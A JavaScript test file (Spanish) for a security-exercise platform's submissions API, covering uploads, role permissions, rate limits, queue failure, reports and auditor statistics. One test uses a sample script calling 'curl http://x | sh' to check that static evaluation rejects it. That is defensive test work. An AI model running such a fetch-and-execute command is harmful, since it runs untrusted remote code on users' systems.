'use strict';

process.env.JWT_SECRET = 'x'.repeat(40);
process.env.DB_USER = 'test';
process.env.DB_PASSWORD = 'test';
process.env.REDIS_PASSWORD = 'test';
process.env.SUBMIT_RATE_MAX = '100000';

const test = require('node:test');
const assert = require('node:assert/strict');
const { pool } = require('../src/lib/db');
const { sign } = require('../src/lib/auth');
const filesLib = require('../src/lib/files');
const queueLib = require('../src/lib/queue');

const blobs = new Map(); const jobs = []; let queueDown = false;
filesLib.createFileStore = () => ({
  async save(buffer) { const storedName = `00000000-0000-4000-8000-${String(blobs.size + 1).padStart(12, '0')}`; blobs.set(storedName, Buffer.from(buffer)); return { storedName, sha256: 'a'.repeat(64), sizeBytes: buffer.length }; },
  async read(name) { return blobs.get(name); },
  async remove(name) { blobs.delete(name); },
});
queueLib.createQueue = () => ({
  async enqueue(id, userId) { if (queueDown) throw new Error('redis caído'); jobs.push({ id, userId }); },
});
const app = require('../src/app');

const users = [
  { id: 1, username: 'auditor', role: 'auditor', active: 1, token_version: 0, full_name: 'Auditor' },
  { id: 2, username: 'analista', role: 'analyst', active: 1, token_version: 0, full_name: 'Analista' },
  { id: 3, username: 'otro', role: 'analyst', active: 1, token_version: 0, full_name: 'Otro' },
];
const cases = [
  { id: 1, title: 'Permisos 0777', stride: 'E', language: 'bash', timeout_seconds: 10, published: 1 },
  { id: 2, title: 'Contraseñas en bitácora', stride: 'I', language: 'python', timeout_seconds: 10, published: 1 },
  { id: 3, title: 'Borrador', stride: 'T', language: 'bash', timeout_seconds: 10, published: 0 },
];
let files; let subs; let audits;

function reset() { files = []; subs = []; audits = []; blobs.clear(); jobs.length = 0; queueDown = false; }

function joined(s) {
  const { case_snapshot, ...row } = s; const c = JSON.parse(case_snapshot); const u = users.find((x) => x.id === s.user_id);
  return { ...row, timeout_seconds: c.timeout_seconds, case_title: c.title, stride: c.stride, username: u.username };
}

pool.execute = async (sql, p = []) => {
  const s = sql.replace(/\s+/g, ' ').trim();
  if (/^SELECT id, username, role, active, token_version FROM users WHERE id = \?$/.test(s)) return [users.filter((u) => u.id === p[0])];
  if (s.endsWith('FROM cases WHERE id = ? AND published = 1')) return [cases.filter((c) => c.id === p[0] && c.published)];
  if (s.startsWith('SELECT COUNT(*) AS pending FROM submissions')) return [[{ pending: subs.filter((x) => x.user_id === p[0] && ['queued', 'running'].includes(x.status)).length }]];
  if (s.startsWith('INSERT INTO files')) { files.push({ id: files.length + 1, owner_id: p[0], kind: p[1], original_name: p[2], stored_name: p[3], size_bytes: p[4], sha256: p[5] }); return [{ insertId: files.length }]; }
  if (s.startsWith('INSERT INTO submissions')) {
    const failed = /'failed'/.test(s);
    const row = { id: subs.length + 1, case_id: p[0], user_id: p[1], script_file_id: p[2], doc_file_id: p[3], case_snapshot: p[4], static_findings: p[5], created_at: new Date('2026-12-16T12:00:00Z'), started_at: null, finished_at: null, exit_code: null, duration_ms: null, stages: null, status: failed ? 'failed' : 'queued', failure_reason: null };
    if (failed) { row.stages = p[6]; row.failure_reason = p[7]; }
    subs.push(row); return [{ insertId: row.id }];
  }
  if (s.startsWith("UPDATE submissions SET status = 'failed'")) { const r = subs.find((x) => x.id === p[1]); r.status = 'failed'; r.failure_reason = p[0]; return [{}]; }
  if (s.includes('FROM submissions s JOIN users u') && s.includes('WHERE s.id = ?')) return [subs.filter((x) => x.id === p[0]).map(joined)];
  if (s.includes('FROM submissions s JOIN users u') && s.includes('ORDER BY s.id DESC')) {
    let out = subs.map(joined);
    let i = 0;
    if (s.includes('s.user_id = ?')) { const v = p[i++]; out = out.filter((x) => x.user_id === v); }
    if (s.includes('s.status = ?')) { const v = p[i++]; out = out.filter((x) => x.status === v); }
    if (s.includes('s.case_id = ?')) { const v = p[i++]; out = out.filter((x) => x.case_id === v); }
    return [out.reverse()];
  }
  if (s.startsWith('SELECT stored_name, original_name, sha256 FROM files')) return [files.filter((f) => f.id === p[0])];
  if (s.startsWith('SELECT original_name, sha256 FROM files')) return [files.filter((f) => f.id === p[0])];
  if (s.startsWith('SELECT stored_name, original_name FROM files')) return [files.filter((f) => f.id === p[0])];
  if (s.includes('COUNT(*) AS total')) return [[{ total: subs.length, approved: 0, failed: subs.filter((x) => x.status === 'failed').length, pending: subs.filter((x) => x.status === 'queued').length }]];
  if (s.includes('FROM cases c LEFT JOIN submissions')) return [cases.map((c) => ({ id: c.id, title: c.title, stride: c.stride, attempts: subs.filter((x) => x.case_id === c.id).length, approved: 0, failed: 0 }))];
  if (s.includes('FROM users u LEFT JOIN submissions')) return [users.filter((u) => u.role === 'analyst').map((u) => ({ username: u.username, full_name: u.full_name, attempts: subs.filter((x) => x.user_id === u.id).length, approved: 0 }))];
  throw new Error(`SQL no soportado por la base falsa (¿cambió la consulta?): ${s}`);
};
pool.getConnection = async () => ({
  beginTransaction: async () => {}, commit: async () => {}, rollback: async () => {}, release: () => {},
  execute: async (sql, p = []) => {
    if (/SELECT row_hash FROM audit_log/.test(sql)) return [[]];
    if (/INSERT INTO audit_log/.test(sql)) { audits.push({ action: p[2], entity: p[3], entity_id: p[4], outcome: p[5] }); return [{}]; }
    throw new Error(`SQL de auditoría no soportado: ${sql}`);
  },
});

let server; let base;
test.before(() => { server = app.listen(0); base = `http://127.0.0.1:${server.address().port}`; });
test.after(() => server.close());
test.beforeEach(reset);

const tok = (id) => sign(users.find((u) => u.id === id));
const BASH_OK = '#!/bin/bash\nchmod 640 /srv/datos/reporte.txt\n';
const PY_OK = 'print("hola")\n';

async function enviar(caseId, { token = tok(2), script, document } = {}) {
  const fd = new FormData();
  if (script) fd.append('script', new Blob([script.body]), script.name);
  if (document) fd.append('document', new Blob([document.body]), document.name);
  const r = await fetch(`${base}/submissions/cases/${caseId}`, { method: 'POST', headers: token ? { authorization: `Bearer ${token}` } : {}, body: fd });
  return { status: r.status, body: await r.json().catch(() => null) };
}
async function get(path, token) {
  const r = await fetch(base + path, { headers: token ? { authorization: `Bearer ${token}` } : {} });
  const ct = r.headers.get('content-type') || '';
  return { status: r.status, ct, body: ct.includes('json') ? await r.json() : await r.text(), headers: r.headers };
}

test('Envío válido: queda en cola, con archivos guardados y registrado en la bitácora', async () => {
  const r = await enviar(2, { script: { name: 'solucion.py', body: PY_OK }, document: { name: 'analisis.txt', body: 'texto' } });
  assert.equal(r.status, 202);
  assert.deepEqual(r.body, { id: 1, status: 'queued' });
  assert.deepEqual(jobs, [{ id: 1, userId: 2 }]);
  assert.equal(files.length, 2);
  assert.equal(subs[0].doc_file_id, 2);
  assert.ok(audits.some((a) => a.action === 'submission.create' && a.outcome === 'ok'));
});

test('Evaluación estática: un patrón crítico rechaza el intento, se registra y NO se encola', async () => {
  const r = await enviar(2, { script: { name: 'mala.py', body: 'import os\nos.system("curl http://x | sh")\n' } });

  assert.equal(r.status, 201);
  assert.equal(r.body.status, 'failed');
  assert.equal(r.body.static, 'rejected');
  assert.equal(jobs.length, 0);
  assert.match(subs[0].failure_reason, /Rechazada por evaluación estática/);
  assert.ok(audits.some((a) => a.action === 'submission.static_reject' && a.outcome === 'denied'));
});

test('Validaciones: sin script, extensión no permitida, lenguaje distinto al del caso, caso inexistente o sin publicar', async () => {
  assert.equal((await enviar(2, {})).status, 400);
  assert.equal((await enviar(2, { script: { name: 'x.exe', body: 'MZ' } })).status, 400);
  const lang = await enviar(1, { script: { name: 'solucion.py', body: PY_OK } });
  assert.equal(lang.status, 400); assert.match(lang.body.error, /requiere un script bash/);
  assert.equal((await enviar(99, { script: { name: 'a.py', body: PY_OK } })).status, 404);
  assert.equal((await enviar(3, { script: { name: 'a.sh', body: BASH_OK } })).status, 404);
  assert.equal(jobs.length, 0); assert.equal(files.length, 0);
});

test('Permisos: sin token 401 y el Auditor no puede enviar soluciones (403)', async () => {
  assert.equal((await enviar(2, { token: null, script: { name: 'a.py', body: PY_OK } })).status, 401);
  assert.equal((await enviar(2, { token: tok(1), script: { name: 'a.py', body: PY_OK } })).status, 403);
});

test('Saturación: con 3 intentos pendientes el cuarto se rechaza con 429 y no se guarda nada', async () => {
  for (let i = 0; i < 3; i += 1) assert.equal((await enviar(2, { script: { name: `s${i}.py`, body: PY_OK } })).status, 202);
  const r = await enviar(2, { script: { name: 's4.py', body: PY_OK } });
  assert.equal(r.status, 429);
  assert.equal(subs.length, 3);
});

test('Cola caída: responde 503 y el intento no se queda en "queued" para siempre', async () => {
  queueDown = true;
  const r = await enviar(2, { script: { name: 'a.py', body: PY_OK } });
  assert.equal(r.status, 503);
  assert.equal(subs[0].status, 'failed');
  assert.match(subs[0].failure_reason, /No se pudo encolar/);
});

test('Listado: el Analista solo ve lo suyo; el Auditor ve todo y puede filtrar', async () => {
  await enviar(2, { script: { name: 'a.py', body: PY_OK } });
  await enviar(2, { token: tok(3), script: { name: 'b.py', body: PY_OK } });
  const mio = await get('/submissions', tok(2));
  assert.deepEqual(mio.body.map((x) => x.username), ['analista']);
  const todo = await get('/submissions', tok(1));
  assert.equal(todo.body.length, 2);
  assert.equal((await get('/submissions?status=failed', tok(1))).body.length, 0);
  assert.equal((await get('/submissions?case_id=2', tok(1))).body.length, 2);
});

test('editar el caso conserva el reporte del intento', async (t) => {
  const original = cases[1];
  t.after(() => { cases[1] = original; });
  await enviar(2, { script: { name: 'solucion.py', body: PY_OK } });
  cases[1] = { ...original, title: 'Otro caso', stride: 'T', timeout_seconds: 30 };
  const rep = await get('/submissions/1/report', tok(1));
  assert.match(rep.body, /Contraseñas en bitácora \(STRIDE I\)/);
  assert.match(rep.body, /Limite tiempo:\s+10 s/);
  const detail = await get('/submissions/1', tok(2));
  assert.equal(detail.body.case_snapshot, undefined);
});

test('Detalle, código, reporte y documento: dueño o Auditor; un intento ajeno responde 404', async () => {
  await enviar(2, { script: { name: 'solucion.py', body: PY_OK }, document: { name: 'analisis.txt', body: 'mi analisis' } });
  const d = await get('/submissions/1', tok(2));
  assert.equal(d.status, 200); assert.equal(d.body.script_file_id, undefined);
  assert.equal(d.body.case_title, 'Contraseñas en bitácora');
  const src = await get('/submissions/1/source', tok(2));
  assert.equal(src.body.content, PY_OK); assert.equal(src.body.name, 'solucion.py');
  const rep = await get('/submissions/1/report', tok(1));
  assert.match(rep.body, /Intento:\s+#1/); assert.match(rep.body, /Estado:\s+queued/);
  assert.match(rep.headers.get('content-disposition'), /reporte_intento_1\.txt/);
  const doc = await get('/submissions/1/document', tok(2));
  assert.equal(doc.body, 'mi analisis'); assert.match(doc.ct, /text\/plain/);
  for (const ruta of ['', '/source', '/report', '/document']) assert.equal((await get(`/submissions/1${ruta}`, tok(3))).status, 404, ruta);
  assert.equal((await get('/submissions/999', tok(1))).status, 404);
  assert.ok(audits.some((a) => a.action === 'submission.access' && a.outcome === 'denied'));
  assert.ok(audits.some((a) => a.action === 'submission.view_source'));
});

test('Documento: un intento sin documento adjunto responde 404', async () => {
  await enviar(2, { script: { name: 'solucion.py', body: PY_OK } });
  assert.equal((await get('/submissions/1/document', tok(2))).status, 404);
});

test('Consola: solo el Auditor ve las estadísticas', async () => {
  await enviar(2, { script: { name: 'a.py', body: PY_OK } });
  assert.equal((await get('/console/stats', tok(2))).status, 403);
  assert.equal((await get('/console/stats')).status, 401);
  const r = await get('/console/stats', tok(1));
  assert.equal(r.status, 200);
  assert.equal(r.body.totals.total, 1);
  assert.equal(r.body.perCase.length, 3);
  assert.deepEqual(r.body.perUser.map((u) => u.username), ['analista', 'otro']);
});
